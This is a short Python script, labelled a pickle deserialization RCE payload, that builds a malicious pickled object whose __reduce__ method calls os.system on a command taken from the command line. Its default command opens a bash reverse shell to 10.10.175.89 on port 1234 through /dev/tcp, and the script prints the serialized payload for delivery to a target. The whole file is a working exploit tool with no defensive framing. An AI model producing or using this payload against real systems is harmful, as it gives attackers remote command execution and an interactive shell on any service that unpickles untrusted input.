# -*- coding: utf-8 -*-
#!/usr/bin/python
#
# Pickle deserialization RCE payload.
# To be invoked with command to execute at it's first parameter.
# Otherwise, the default one will be used.

try: 
      import cPickle as pickle
except:
      import pickle

import sys, base64, os
import pprint
DEFAULT_COMMAND = "bash -c 'bash -i  >& /dev/tcp/10.10.175.89/1234 0>&1'"
COMMAND = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_COMMAND

class PickleRce(object):
    def __reduce__(self):
        return (os.system,(COMMAND,))
data = PickleRce()
# pprint.pprint(data)
process = pickle.dumps(data)
print(process)
# print(base64.b64encode(pickle.dumps(data)))
